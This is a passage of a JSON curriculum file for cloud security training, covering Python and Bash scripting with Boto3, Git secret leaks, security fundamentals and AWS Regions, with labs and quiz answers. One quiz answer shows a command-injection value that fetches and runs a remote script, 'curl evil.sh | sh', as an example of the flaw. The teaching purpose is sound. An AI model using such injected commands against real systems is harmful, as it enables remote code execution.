      "Key ideas: variables (`NAME=value`, used as `\"$NAME\"`, always quoted), pipes (`|`) that pass one command's output to the next, exit codes (0 means success), `if` and `for` loops, and the text tools `grep`, `awk`, `sed`, `sort`, `uniq`, `cut`. For JSON, which is what AWS returns, use `jq` or the AWS CLI's own `--query` option.",
      {
        "code": "aws ec2 describe-security-groups \\\n  --query \"SecurityGroups[?IpPermissions[?IpRanges[?CidrIp=='0.0.0.0/0']]].[GroupId,GroupName]\" \\\n  --output table",
        "lang": "bash"
      },
      {
        "h": "Python essentials"
      },
      "Python basics you need: variables and types (str, int, list, dict), `if`/`for`, functions, exceptions (`try`/`except`), reading files, the `json` module, and installing packages with `pip` inside a **virtual environment** (`python -m venv .venv`), which keeps each project's packages separate. Dictionaries and lists map directly onto JSON, so cloud API responses become ordinary Python objects.",
      {
        "h": "Boto3: talking to AWS from Python"
      },
      "Boto3 is the AWS SDK for Python. You create a client for a service and call API operations, which have the same names as in the AWS CLI. Credentials come from the standard chain: environment variables, the `~/.aws` config files (ideally an IAM Identity Center SSO profile), or, on AWS compute, the attached role. Never write access keys into the script.",
      {
        "code": "import boto3\nfrom botocore.exceptions import ClientError\n\ns3 = boto3.client(\"s3\")\nfor b in s3.list_buckets()[\"Buckets\"]:\n    name = b[\"Name\"]\n    try:\n        cfg = s3.get_public_access_block(Bucket=name)[\"PublicAccessBlockConfiguration\"]\n        ok = all(cfg.values())\n    except ClientError as e:\n        if e.response[\"Error\"][\"Code\"] == \"NoSuchPublicAccessBlockConfiguration\":\n            ok = False\n        else:\n            raise\n    print(f\"{name}: {'OK' if ok else 'CHECK - public access block not fully on'}\")",
        "lang": "python"
      },
      "Two habits matter. First, **pagination**: most list APIs return results in pages, so use `client.get_paginator(\"list_objects_v2\")` rather than one call, or you will silently miss resources. Second, **regions**: many services are regional, so a real scanner loops over every enabled region.",
      "Good security scripts also produce output other tools can use. Print or save results as JSON or CSV with the account id, region, resource id, check name and result, so you can load them into a spreadsheet, a SIEM or a ticket. Return a non-zero exit code when a check fails, so a CI pipeline or scheduled job can alert on it. Log what was checked as well as what failed, because an auditor will ask how you know a resource was compliant, not just which ones were not. Finally, keep each check small and in its own function: it is easier to test with a fake response, and easier to reuse later when you turn the same logic into a Lambda for auto-remediation in the AWS security phase.",
      {
        "h": "Writing scripts safely"
      },
      {
        "ul": [
          "No secrets in code. Read them from the environment or a secrets manager, and add `.env` to `.gitignore`.",
          "Validate input. Never pass user input into `eval`, `os.system` or `subprocess` with `shell=True`; that is command injection.",
          "Use least privilege: run read-only checks with a read-only role such as the AWS managed `SecurityAudit` policy.",
          "Handle errors explicitly instead of swallowing them, so a permission error does not look like a clean result.",
          "Lint your code: ShellCheck for Bash, and `ruff` or `pylint` for Python, plus Bandit, a Python security linter."
        ]
      },
      {
        "h": "Tools then and now"
      },
      "Traditionally, admins wrote cron jobs with Bash and Perl. Today Python with Boto3, the AWS CLI and AWS Lambda run most cloud automation, and tools like Prowler wrap hundreds of such checks. AI coding assistants (GitHub Copilot, Amazon Q Developer, Claude and others) can write a first draft of a script in seconds. They are worth using, but they sometimes invent API parameters, skip pagination or add `verify=False`; your job is to read every line, run it against a test account first, and understand it well enough to explain in an interview."
    ],
    "terms": [
      [
        "Shebang",
        "The first line of a script, such as #!/usr/bin/env bash, which tells the system which interpreter runs it."
      ],
      [
        "set -euo pipefail",
        "Bash options that stop the script on errors, unset variables and failures inside pipes."
      ],
      [
        "Pipe",
        "The | operator, which sends one command's output into the next command's input."
      ],
      [
        "Exit code",
        "The number a program returns when it ends; 0 means success and anything else means an error."
      ],
      [
        "JSON",
        "JavaScript Object Notation, a text format of keys, values, lists and objects; AWS APIs return it."
      ],
      [
        "jq",
        "A command-line tool for filtering and reshaping JSON."
      ],
      [
        "JMESPath (--query)",
        "The query language the AWS CLI uses in its --query option to filter JSON output."
      ],
      [
        "Virtual environment",
        "An isolated folder of Python packages for one project, created with python -m venv."
      ],
      [
        "SDK",
        "Software development kit; a library for calling a service's API from a programming language."
      ],
      [
        "Boto3",
        "The official AWS SDK for Python."
      ],
      [
        "Pagination",
        "Returning API results in pages; you must request each page to see everything."
      ],
      [
        "Credential chain",
        "The ordered list of places an SDK looks for credentials: environment, config files, then attached roles."
      ],
      [
        "Command injection",
        "A flaw where untrusted input is run as part of a shell command, letting an attacker run their own commands."
      ],
      [
        "Linter",
        "A tool that checks code for errors and risky patterns without running it, such as ShellCheck or Bandit."
      ]
    ],
    "lab": {
      "title": "Script a read-only AWS security check",
      "cost": "Free tier",
      "steps": [
        "Install Python 3 if you do not already have it, create a project folder, run `python -m venv .venv`, activate it and `pip install boto3`.",
        "In your own AWS account, set up the AWS CLI with an IAM Identity Center profile (`aws configure sso`) or a user that has only the `SecurityAudit` and `ViewOnlyAccess` managed policies.",
        "Create two test S3 buckets: one with default settings, and one where you turn off Block Public Access (but do not add any public policy or objects).",
        "Write the Boto3 script from the explanation, run it and confirm it flags the second bucket.",
        "Add a second check: loop over all regions from `ec2.describe_regions()` and print security groups with `0.0.0.0/0` on port 22, using a paginator.",
        "Write the Bash failed-login counter, paste it into shellcheck.net and fix every warning.",
        "Delete both test buckets afterwards with `aws s3 rb s3://bucket-name --force`."
      ],
      "verify": "Your Python script prints CHECK for the bucket with Block Public Access off and OK for the other, and finds a test security group you open on port 22 in a non-default region."
    },
    "resources": [
      {
        "t": "The Python Tutorial",
        "u": "https://docs.python.org/3/tutorial/",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Automate the Boring Stuff with Python",
        "u": "https://automatetheboringstuff.com/",
        "k": "Book",
        "free": true
      },
      {
        "t": "Boto3 Quickstart",
        "u": "https://boto3.amazonaws.com/v1/documentation/api/latest/guide/quickstart.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "AWS CLI User Guide",
        "u": "https://docs.aws.amazon.com/cli/latest/userguide/cli-chap-welcome.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Configuring IAM Identity Center authentication with the AWS CLI",
        "u": "https://docs.aws.amazon.com/cli/latest/userguide/cli-configure-sso.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "ShellCheck",
        "u": "https://www.shellcheck.net/",
        "k": "Tool",
        "free": true
      }
    ],
    "check": [
      {
        "q": "Your scanner reports 1,000 S3 objects but the console shows more. What is the likely bug?",
        "a": "The script almost certainly made a single list_objects_v2 call, which returns at most 1,000 keys per page. It needs to use a paginator or loop on the continuation token until IsTruncated is false. Missing pagination is a classic silent failure in security tooling because the output looks normal."
      },
      {
        "q": "Why put `set -euo pipefail` at the top of Bash scripts?",
        "a": "By default Bash keeps going after a failed command and treats unset variables as empty, so a script can do damage or report success after something broke. `-e` stops on errors, `-u` stops on unset variables, and `pipefail` makes a pipeline fail if any part fails. For a security check this prevents a permissions error from looking like a clean result."
      },
      {
        "q": "A colleague's Lambda builds a shell command with `os.system('ping ' + host)` where host comes from an API request. What is the problem and the fix?",
        "a": "This is command injection: a host value like `8.8.8.8; curl evil.sh | sh` runs extra commands with the Lambda's permissions. The fix is to validate the input against a strict pattern, and call programs with an argument list, `subprocess.run(['ping', '-c', '1', host])`, without shell=True, or better, use a library instead of a shell command."
      },
      {
        "q": "How should a Python script get AWS credentials?",
        "a": "Through the SDK's default credential chain, never from keys written in the code. On a laptop that should be a short-lived IAM Identity Center profile; on EC2, Lambda or ECS it is the attached IAM role; in CI it is OIDC federation. This means no long-lived secret can leak through source control."
      },
      {
        "q": "An AI assistant wrote you a working script. What do you check before running it in a real account?",
        "a": "I read every line and confirm each API call exists in the Boto3 docs, look for missing pagination and region loops, and check it does not disable TLS verification or print secrets. I check what permissions it needs and run it first in a sandbox account with a read-only role. Only then would I use it on a real account."
      }
    ]
  },
  "f-git": {
    "bg": "Git is a distributed version control system that Linus Torvalds wrote in 2005 to manage Linux kernel development, after the project lost free use of its previous tool. GitHub, launched in 2008 and now owned by Microsoft, added hosted repositories, pull requests and later automation through GitHub Actions. Today almost all infrastructure, policies and pipelines live in Git, so Git is where cloud changes are proposed, reviewed and approved. It is also one of the biggest sources of leaked credentials: access keys committed to public repositories are found by automated scanners, sometimes within minutes. A cloud security engineer uses Git daily and must know how to keep secrets out of it and how to protect the branches that deploy to production.",
    "explain": [
      "Git tracks the history of a folder of files. Each saved state is a **commit**, identified by a hash of its content and its parent commit, so history cannot be quietly changed without changing every later hash. Because every clone has the full history, deleting a file in a new commit does not remove it from the past. That single fact explains most Git security incidents.",
      {
        "h": "The everyday workflow"
      },
      "Files move through three places: the working directory (what you edit), the staging area (what will go into the next commit) and the repository history. A **branch** is a movable pointer to a commit, letting you work on a change without touching `main`. A **remote** such as GitHub holds a shared copy you `push` to and `pull` from.",
      {
        "code": "git clone https://github.com/you/infra.git && cd infra\ngit switch -c fix-sg-rule          # new branch\n# ... edit files ...\ngit status                         # what changed?\ngit diff                           # exactly how?\ngit add main.tf\ngit commit -m \"Restrict SSH to admin CIDR\"\ngit push -u origin fix-sg-rule     # then open a pull request on GitHub",
        "lang": "bash"
      },
      "A **pull request** (PR) asks to merge your branch into `main`. Teammates review the diff, automated checks run, and only then is it merged. In infrastructure work, the PR is the change approval: who changed what, who approved it and when, all recorded. Auditors rely on this trail, so treat review seriously rather than clicking approve.",
      {
        "h": "Secrets in Git"
      },
      "Developers commit secrets by accident all the time: an `.env` file, an AWS access key in a test script, a private key in a config folder. If the repository is public, automated bots harvest it quickly; AWS itself watches public GitHub for its key format and may attach a quarantine policy to leaked keys and notify you, but you must not rely on that. Even in a private repo, everyone with read access, and anyone who later compromises it, gets the key.",
      {
        "ul": [
          "Prevent: add secret files to `.gitignore`, use a pre-commit hook such as gitleaks to block commits that contain secrets, and turn on GitHub secret scanning push protection, which rejects pushes containing known secret formats.",
          "Detect: run gitleaks or TruffleHog over the whole history, and enable GitHub secret scanning alerts.",
          "Respond: if a secret was pushed, **rotate it first** (deactivate and replace the key), then check logs such as CloudTrail for its use. Rewriting history with `git filter-repo` only helps afterwards, because clones and forks may already have the old commits."
        ]
      },
      {
        "code": "gitleaks git -v .            # scan the repo history (gitleaks v8.19+; older versions use 'gitleaks detect')\ngit log -p -S 'AKIA'         # find commits that added or removed text containing AKIA",
        "lang": "bash"
      },
      "AWS long-term access key ids start with `AKIA`, which is why it is a good search string. Better still is to not have long-term keys at all: the CI/CD topic later in this phase shows how GitHub Actions can use OIDC to get short-lived AWS credentials with no stored key.",
      {
        "h": "Protecting the repository"
      },
      "If an attacker can push to the branch that deploys infrastructure, they own your cloud. Protect it:",
      {
        "ul": [
          "Branch protection rules or rulesets on `main`: require pull requests, at least one approving review, passing status checks, and block force pushes and deletion.",
          "CODEOWNERS file: require review from the security team for sensitive paths such as `iam/` or `.github/workflows/`.",
          "Signed commits: sign with an SSH or GPG key so GitHub shows Verified and you know the author really made the commit.",
          "Account security: enforce two-factor authentication in the organisation, use fine-grained personal access tokens with an expiry, and review third-party app access.",
          "Dependabot alerts and updates to keep dependencies patched."
        ]
      },
      {
        "h": "Common mistakes"
      },
      "Running `git add .` without checking `git status` first, which sweeps in secrets and build output. Deleting a leaked key from the file and assuming it is gone. Using force push on shared branches, which rewrites others' history. Giving every developer admin rights on the repository, which lets them disable branch protection. Storing Terraform state files in Git; state can contain secrets in plain text and belongs in a protected remote backend, covered in the Terraform topic.",
      "Tools have moved from manual review to automated guards: GitHub Advanced Security (code scanning, secret scanning), gitleaks and TruffleHog in CI, and AI reviewers that comment on pull requests. AI review can catch obvious issues, but a human with context must still approve changes to IAM and network rules."
    ],
    "terms": [
      [
        "Version control",
        "A system that records every change to a set of files so you can see who changed what and roll back."
      ],
      [
        "Repository (repo)",
        "A project folder plus its complete Git history."
      ],
      [
        "Commit",
        "A saved snapshot of changes, with an author, message and a hash that depends on all earlier history."
      ],
      [
        "Staging area",
        "The list of changes you have selected with git add to go into the next commit."
      ],
      [
        "Branch",
        "A named pointer to a line of commits, used to work on changes separately from main."
      ],
      [
        "Remote",
        "Another copy of the repository, usually on GitHub, that you push to and pull from."
      ],
      [
        "Pull request (PR)",
        "A GitHub request to merge one branch into another, where the change is reviewed and checked."
      ],
      [
        ".gitignore",
        "A file listing paths Git should never track, such as .env files and build output."
      ],
      [
        "Pre-commit hook",
        "A script Git runs before each commit; it can block commits that fail checks such as secret scanning."
      ],
      [
        "Secret scanning push protection",
        "A GitHub feature that blocks a push if it contains a recognised secret pattern."
      ],
      [
        "Branch protection / rulesets",
        "GitHub rules that restrict how a branch can be changed, such as requiring reviews and passing checks."
      ],
      [
        "CODEOWNERS",
        "A file mapping paths to the people or teams whose review is required for changes there."
      ],
      [
        "Signed commit",
        "A commit carrying a cryptographic signature from the author's GPG or SSH key, shown as Verified on GitHub."
      ],
      [
        "Force push",
        "Overwriting a remote branch's history with your own, which can destroy others' commits."
      ]
    ],
    "lab": {
      "title": "Catch a leaked secret and protect main",
      "cost": "Free",
      "steps": [
        "Install Git if needed and create a free GitHub account with two-factor authentication turned on.",
        "Practise branching visually on learngitbranching.js.org for 30 minutes.",
        "Create a new private repository, clone it, and add a file containing a fake key, for example the AWS documentation example key id `AKIAIOSFODNN7EXAMPLE`. Commit it, then delete it in a second commit.",
        "Install gitleaks (a single binary from its GitHub releases page) and run it over the repository. Confirm it finds the key even though the file is deleted.",
        "Run `git log -p -S AKIA` to see the commit that introduced it.",
        "In the repository settings, add a branch ruleset for `main` requiring a pull request with one approval and blocking force pushes. Try `git push origin main` directly and see it refused.",
        "Set up commit signing with your SSH key (`git config gpg.format ssh` and `user.signingkey`), add the key to GitHub as a signing key, and push a signed commit through a PR."
      ],
      "verify": "gitleaks reports the fake key from history, a direct push to main is rejected, and your PR commit shows a Verified badge on GitHub."
    },
    "resources": [
      {
        "t": "Pro Git book",
        "u": "https://git-scm.com/book/en/v2",
        "k": "Book",
        "free": true
      },
      {
        "t": "Learn Git Branching",
        "u": "https://learngitbranching.js.org/",
        "k": "Lab",
        "free": true
      },
      {
        "t": "GitHub Docs: Get started",
        "u": "https://docs.github.com/en/get-started",
        "k": "Docs",
        "free": true
      },
      {
        "t": "About secret scanning",
        "u": "https://docs.github.com/en/code-security/secret-scanning/introduction/about-secret-scanning",
        "k": "Docs",
        "free": true
      },
      {
        "t": "About protected branches",
        "u": "https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-protected-branches/about-protected-branches",
        "k": "Docs",
        "free": true
      },
      {
        "t": "About commit signature verification",
        "u": "https://docs.github.com/en/authentication/managing-commit-signature-verification/about-commit-signature-verification",
        "k": "Docs",
        "free": true
      },
      {
        "t": "gitleaks",
        "u": "https://github.com/gitleaks/gitleaks",
        "k": "Tool",
        "free": true
      }
    ],
    "check": [
      {
        "q": "A developer tells you they pushed an AWS access key to GitHub but deleted it in the next commit. What do you do?",
        "a": "I treat the key as compromised because it is still in history and may already be harvested. First I deactivate and rotate the key, then check CloudTrail for any calls made with that access key id since the push, looking for unknown IPs or new resources. Then I clean the history if needed, add gitleaks or push protection to stop a repeat, and ideally replace long-term keys with roles or OIDC."
      },
      {
        "q": "Why is the Git repository part of your cloud attack surface?",
        "a": "In infrastructure-as-code setups, merging to main triggers a pipeline that changes the cloud, so anyone who can push or approve there can change IAM, networks and data. Repositories also leak secrets and reveal architecture. That is why branch protection, required reviews, CODEOWNERS on sensitive paths and strong account security are cloud controls, not just developer hygiene."
      },
      {
        "q": "What does a signed commit prove and what does it not prove?",
        "a": "It proves the commit was made by someone holding the signing key registered to that account and that it was not changed since. It does not prove the code is safe or that the account itself was not compromised, and Git author names alone can be faked without a signature. It is one layer combined with review and protected branches."
      },
      {
        "q": "Explain the difference between git merge and git rebase in one or two sentences, and why force pushes are risky.",
        "a": "Merge joins two branches with a merge commit and keeps both histories, while rebase replays your commits on top of another branch to make a straight line, rewriting their hashes. Because rebasing rewrites history, pushing it needs a force push, which can overwrite commits others pushed, so force pushes should be blocked on shared branches."
      }
    ]
  },
  "f-secfund": {
    "bg": "Security fundamentals are the shared vocabulary and mental models every security role uses: what we protect, from whom, and how we decide what is good enough. Many of these ideas, like least privilege and defence in depth, come from military and early computer security research in the 1970s, while risk frameworks such as the NIST Cybersecurity Framework (first published in 2014, version 2.0 in 2024) turned them into a common business language. Cloud changed where controls sit but not the principles. Interviewers check these basics first, and the CompTIA Security+ certification for this phase is built around them.",
    "explain": [
      "Security is about managing risk to information and systems, not reaching zero risk. The ideas below are the lens you will apply to every later topic.",
      {
        "h": "The CIA triad and AAA"
      },
      "**Confidentiality** means only authorised people see data (encryption, access control). **Integrity** means data and systems are not changed improperly (hashes, signatures, change control). **Availability** means systems work when needed (redundancy, backups, DDoS protection). Most incidents hit one or more: a leaked S3 bucket breaks confidentiality, ransomware breaks availability and often integrity.",
      "**AAA** is how access is controlled: **authentication** (proving who you are, for example password plus MFA), **authorisation** (deciding what you may do, for example an IAM policy) and **accounting** (recording what you did, for example CloudTrail). Authentication factors are something you know, something you have and something you are; MFA combines two different kinds. Phishing-resistant MFA, such as FIDO2 security keys and passkeys, is now the recommended standard because codes from apps or SMS can be phished.",
      {
        "h": "Core principles"
      },
      {
        "ul": [
          "**Least privilege**: give each person or program only the access it needs, for only as long as it needs it.",
          "**Defence in depth**: layer independent controls so one failure is not a breach, for example network rules, IAM, encryption and monitoring together.",
          "**Separation of duties**: no single person can complete a sensitive action alone, for example the person who writes a change does not approve it.",
          "**Secure by default** and **fail secure**: the default setting is the safe one, and on error the system denies rather than allows.",
          "**Zero trust**: never trust a request because of its network location; verify identity, device and context on every request (described in NIST SP 800-207).",
          "**Attack surface reduction**: every open port, user and package is something to attack, so remove what you do not need."
        ]
      },
      {
        "h": "Risk: threats, vulnerabilities and controls"
      },
      "A **vulnerability** is a weakness (an unpatched library, a public bucket). A **threat** is something that could exploit it (a criminal group, an insider, a bot). **Risk** combines how likely that is with how bad the impact would be. Organisations respond to risk in four ways: mitigate it with controls, transfer it (insurance, a managed service), avoid it (do not do the risky thing) or accept it (document and sign off). Known public vulnerabilities get a **CVE** identifier, and CVSS gives a severity score from 0 to 10; severity is not the same as risk, because a critical CVE on an unreachable test box may matter less than a medium one on an internet-facing login page.",
      "Controls are grouped by type: preventive (block it, such as a security group), detective (notice it, such as GuardDuty), corrective (fix it, such as automated remediation), plus deterrent and compensating controls. They are also grouped by nature: technical, administrative (policies, training) and physical.",
      {
        "h": "Attackers and the kill chain"
      },
      "Common threat actors: opportunistic criminals running automated scans, ransomware groups, insiders, hacktivists and state-sponsored groups. Their typical path: reconnaissance, initial access (phishing, leaked credentials, exploiting a public app), execution, persistence, privilege escalation, lateral movement, and finally actions on objectives such as data theft or encryption. **MITRE ATT&CK** is a free public catalogue of these tactics and techniques from real incidents, with a cloud matrix; you will use it heavily in the detection phase. In cloud incidents, the initial access is very often stolen credentials or a misconfiguration rather than an exotic exploit.",
      {
        "h": "Frameworks and the cloud view"
      },
      "The NIST Cybersecurity Framework 2.0 organises security into six functions: Govern, Identify, Protect, Detect, Respond and Recover. It is a useful checklist when someone asks what a security programme should cover. The OWASP Top 10 is the reference list of web application risks, CIS Controls give a prioritised list of safeguards, and ISO 27001 is the international standard for running an information security management system (covered later in compliance).",
      "Applied to the cloud, the principles stay the same but the tools change: least privilege becomes IAM policies, defence in depth becomes security groups plus WAF plus encryption plus logging, and accounting becomes CloudTrail. AI brings new threats (convincing phishing written by language models, prompt injection against AI features) and new defensive help (AI summarising alerts in SIEMs), both covered in the AI phase.",
      {
        "h": "Common mistakes"
      },
      "Treating compliance as security (passing an audit does not mean you are safe). Focusing only on prevention without detection and response. Rating risk by CVSS alone. Granting broad access to save time and never removing it. Forgetting that people and processes, not just technology, are part of every control."
    ],
    "terms": [
      [
        "CIA triad",
        "Confidentiality, integrity and availability: the three properties security aims to protect."
      ],
      [
        "AAA",
        "Authentication, authorisation and accounting: proving identity, deciding permissions and recording actions."
      ],
      [
        "MFA",
        "Multi-factor authentication: requiring two or more different kinds of proof, such as a password and a security key."
      ],
      [
        "Phishing-resistant MFA",
        "MFA, such as FIDO2 security keys or passkeys, that cannot be relayed by a fake login page because it is bound to the real site."
      ],
      [
        "Least privilege",
        "Giving only the minimum access needed for a task, for the minimum time."
      ],
      [
        "Defence in depth",
        "Using several independent layers of controls so one failure does not cause a breach."
      ],
      [
        "Separation of duties",
        "Splitting sensitive tasks so no single person can complete them alone."
      ],
      [
        "Zero trust",
        "A model where no request is trusted because of its network location; every request is verified."
      ],
      [
        "Vulnerability, threat, risk",
        "A weakness; something that could exploit it; and the combination of likelihood and impact."
      ],
      [
        "CVE",
        "Common Vulnerabilities and Exposures, the public ID system for known vulnerabilities, for example CVE-2021-44228 (Log4Shell)."
      ],
      [
        "CVSS",
        "Common Vulnerability Scoring System, which rates technical severity from 0 to 10."
      ],
      [
        "Control types",
        "Preventive, detective, corrective, deterrent and compensating measures that reduce risk."
      ],
      [
        "Lateral movement",
        "An attacker moving from the first compromised system to others in the environment."
      ],
      [
        "MITRE ATT&CK",
        "A free knowledge base of attacker tactics and techniques observed in real attacks."
      ],
      [
        "NIST CSF",
        "The NIST Cybersecurity Framework, which organises security into Govern, Identify, Protect, Detect, Respond and Recover."
      ]
    ],
    "lab": {
      "title": "Threat-model your own AWS account",
      "cost": "Free",
      "steps": [
        "Draw your personal AWS account on paper: root user, any IAM users or Identity Center users, any resources, and how you log in.",
        "For each item, write which CIA property would be hurt if it were compromised.",
        "List three realistic threats, for example a phished console password, an access key leaked on GitHub, and a forgotten public bucket.",
        "For each threat write one preventive, one detective and one corrective control (for example MFA, a CloudTrail alert, and a runbook to rotate keys).",
        "Map each threat to a MITRE ATT&CK technique using the Cloud matrix on attack.mitre.org (for example Valid Accounts: Cloud Accounts).",
        "Check your root user has MFA (IAM console > Dashboard shows a security recommendation if not) and add it if missing.",
        "Watch the first section of Professor Messer's free Security+ SY0-701 course and add any new terms to your notes."
      ],
      "verify": "You have a one-page table of threats, ATT&CK technique ids and three control types each, and the IAM dashboard shows MFA on the root user."
    },
    "resources": [
      {
        "t": "NIST Cybersecurity Framework",
        "u": "https://www.nist.gov/cyberframework",
        "k": "Docs",
        "free": true
      },
      {
        "t": "NIST SP 800-207: Zero Trust Architecture",
        "u": "https://csrc.nist.gov/pubs/sp/800/207/final",
        "k": "Docs",
        "free": true
      },
      {
        "t": "MITRE ATT&CK",
        "u": "https://attack.mitre.org/",
        "k": "Docs",
        "free": true
      },
      {
        "t": "OWASP Top Ten",
        "u": "https://owasp.org/www-project-top-ten/",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Professor Messer CompTIA Security+ SY0-701 Training Course",
        "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/sy0-701-comptia-security-plus-course/",
        "k": "Video",
        "free": true
      },
      {
        "t": "Describe the basic concepts of cybersecurity (Microsoft Learn)",
        "u": "https://learn.microsoft.com/en-us/training/paths/describe-basic-concepts-of-cybersecurity/",
        "k": "Course",
        "free": true
      },
      {
        "t": "NIST CSRC Glossary",
        "u": "https://csrc.nist.gov/glossary",
        "k": "Docs",
        "free": true
      }
    ],
    "check": [
      {
        "q": "Explain defence in depth using an example of a web app on AWS.",
        "a": "Defence in depth means layering independent controls so one failure does not lead to a breach. For a web app: WAF and Shield at the edge, security groups allowing only the load balancer to reach the app, least-privilege IAM roles for the app, encrypted databases with no public access, and CloudTrail plus GuardDuty to detect misuse. If an attacker finds an app bug, the role and network limits still restrict what they can reach, and monitoring alerts us."
      },
      {
        "q": "A scanner reports a CVSS 9.8 vulnerability on an internal test server and a CVSS 6.5 one on the public login page. Which do you fix first?",
        "a": "Probably the login page, because risk depends on exposure and impact, not only severity. The internet-facing system is reachable by anyone and handles credentials, while the test server may not be reachable at all. I would confirm the test server really is isolated and not exploitable through another path, then fix both, with a documented reason for the order."
      },
      {
        "q": "What is zero trust, in plain words?",
        "a": "Zero trust means you never trust a request just because it comes from inside the network. Every request is checked for who is asking, from what device and in what context, and gets only the access it needs. In AWS this looks like strong identity with MFA, short-lived credentials, least-privilege policies and logging every call, rather than relying on the VPC boundary."
      },
      {
        "q": "Give one preventive, one detective and one corrective control for leaked access keys.",
        "a": "Preventive: do not create long-term keys at all, use roles and Identity Center, and block secrets in Git with push protection. Detective: GuardDuty findings or CloudTrail alerts for unusual use of a key. Corrective: an automated or documented runbook that deactivates the key, rotates it and reviews what it did."
      },
      {
        "q": "Why is compliance not the same as security?",
        "a": "Compliance shows you meet a specific set of requirements at the time of an audit, often by sampling evidence. Attackers do not follow the audit scope and environments change daily, so a compliant organisation can still be breached. Good security uses frameworks as a floor, then adds threat-driven controls and continuous monitoring."
      }
    ]
  },
  "a-global": {
    "bg": "Amazon Web Services launched its first public services (SQS, then S3 and EC2) in 2006 and turned servers into something you rent by the second through an API. To give customers speed and resilience, AWS built a global network of Regions and Availability Zones, and to make clear who secures what, it published the shared responsibility model. Many cloud breaches happen because a customer assumed AWS was handling something that was really the customer's job, such as bucket permissions or patching an EC2 instance. You know these ideas from your Solutions Architect certification; this topic re-reads them with a security engineer's eyes: blast radius, data residency and where your controls must live.",
    "explain": [
      "You already know the definitions from the SAA exam. Here we focus on what each piece means for security decisions.",
      {
        "h": "Regions, Availability Zones and edge locations"
      },
      "A **Region** is a separate geographic area, such as `ap-south-1` (Mumbai) or `ap-south-2` (Hyderabad), with its own independent set of services. Each Region contains multiple **Availability Zones** (AZs): one or more data centres with separate power and networking, connected by low-latency links. **Edge locations** host CloudFront, Route 53 and parts of AWS Shield and WAF close to users. There are also Local Zones and Wavelength Zones for low latency, and Outposts that put AWS hardware in your own building.",
      "Security consequences:",
      {
        "ul": [
          "**Isolation and blast radius**: Regions are designed to be isolated from each other, so a failure or misconfiguration in one usually does not affect others. AWS publishes a whitepaper on these fault isolation boundaries.",
          "**Data residency**: data you store in a Region stays there unless you or a service you configure moves it. This matters for laws such as India's Digital Personal Data Protection Act and for customer contracts.",
          "**Coverage**: most security services (GuardDuty, Config, Security Hub, Inspector) are regional, so they must be enabled in every Region you use, and attackers like to launch resources in Regions you forgot to watch.",
          "**Global services**: IAM, Organizations and parts of Route 53 and CloudFront are global; their events are recorded in CloudTrail in `us-east-1`. An organisation-wide CloudTrail trail across all Regions catches everything."
        ]
      },
      "Newer Regions launched after March 2019 are **opt-in**: they are disabled until an administrator enables them. Disabling Regions you do not use, or denying them with a service control policy, shrinks your attack surface.",
      {
        "code": "aws account list-regions --region-opt-status-contains ENABLED ENABLED_BY_DEFAULT --query 'Regions[].RegionName'\naws ec2 describe-availability-zones --region ap-south-1 --query 'AvailabilityZones[].[ZoneName,ZoneId]'",
        "lang": "bash"
      },
      "Note that AZ names like `ap-south-1a` are mapped differently per account; the **AZ ID** (such as `aps1-az1`) is the same physical zone everywhere, which matters when two accounts coordinate.",
      {
        "h": "The shared responsibility model"
      },
      "AWS describes it as security **of** the cloud (AWS) versus security **in** the cloud (you). AWS secures the physical data centres, hardware, the hypervisor and the global network, and runs the managed service software. You secure your data, identities, configuration, network rules, operating systems you run and your application code.",
      "The line moves with the service type:",
      {
        "ul": [
          "**Infrastructure as a service** (EC2): you patch the guest OS, configure the host firewall, install agents and manage everything above the hypervisor.",
          "**Managed services** (RDS): AWS patches the database engine and OS; you still choose network access, encryption, backups, users and parameters.",
          "**Abstracted services** (S3, Lambda, DynamoDB): AWS runs almost everything; you still own access policies, encryption choices, data classification and your function code."
        ]
      },
      "In every case **identity, data and configuration are always yours**. AWS also describes inherited controls (physical security, which you inherit for audits), shared controls (patch and configuration management, where each side does its own layer) and customer-specific controls. For compliance, AWS Artifact gives you AWS's own audit reports, such as SOC 2 and ISO 27001 certificates, to show auditors the AWS half.",
      {
        "h": "Accounts as a security boundary"
      },
      "An AWS **account** is the strongest isolation unit you control: by default, nothing in one account can touch another. Good practice is many accounts (production, development, logging, security tooling) under AWS Organizations, instead of one big account. The **root user** is the identity created with the account email; it has unrestricted access and cannot be limited by IAM policies in that account, so it should have phishing-resistant MFA, no access keys, and be used only for the few tasks that need it. You will build this multi-account setup in the governance topic.",
      {
        "h": "Common mistakes"
      },
      "Assuming AWS patches EC2 operating systems. Assuming encryption or backups are on by default everywhere (many are now, such as default S3 encryption since January 2023, but not all). Enabling GuardDuty only in the home Region. Running everything in one account with the root user. Picking a Region without checking whether the services and compliance programmes you need are available there; check the AWS Regional services list rather than assuming."
    ],
    "terms": [
      [
        "Region",
        "A separate geographic area of AWS, such as ap-south-1 in Mumbai, with its own set of services."
      ],
      [
        "Availability Zone (AZ)",
        "One or more isolated data centres within a Region, with separate power and networking."
      ],
      [
        "AZ ID",
        "A fixed identifier such as aps1-az1 that refers to the same physical AZ in every account, unlike AZ names."
      ],
      [
        "Edge location",
        "An AWS site close to users that runs CloudFront, Route 53 and edge security services."
      ],
      [
        "Opt-in Region",
        "A Region launched after March 2019 that is disabled until an administrator enables it."
      ],
      [
        "Blast radius",
        "How much damage one failure or compromise can cause; smaller is better."
      ],
      [
        "Data residency",
        "Requirements about the country or Region where data is stored and processed."
      ],
      [
        "Shared responsibility model",
        "AWS's split of security duties: AWS secures the cloud itself, customers secure what they put in it."
      ],
      [
        "IaaS / PaaS / SaaS",
        "Infrastructure, platform and software as a service: increasing levels where the provider manages more and you manage less."
      ],
      [
        "Hypervisor",
        "The software that runs virtual machines on physical hardware and keeps them isolated; AWS uses the Nitro system."
      ],
      [
        "Root user",
        "The identity created with an AWS account's email address, with full unrestricted access to that account."
      ],
      [
        "AWS Organizations",
        "The service that groups many AWS accounts under one management account with central billing and policies."
      ],
      [
        "AWS Artifact",
        "A portal for downloading AWS's own compliance reports and agreements."
      ]
    ],
    "lab": {
      "title": "Map your account's footprint and responsibilities",
      "cost": "Free",
      "steps": [
        "Sign in to your own AWS account. In the account menu choose Account, scroll to AWS Regions, and note which Regions are enabled.",
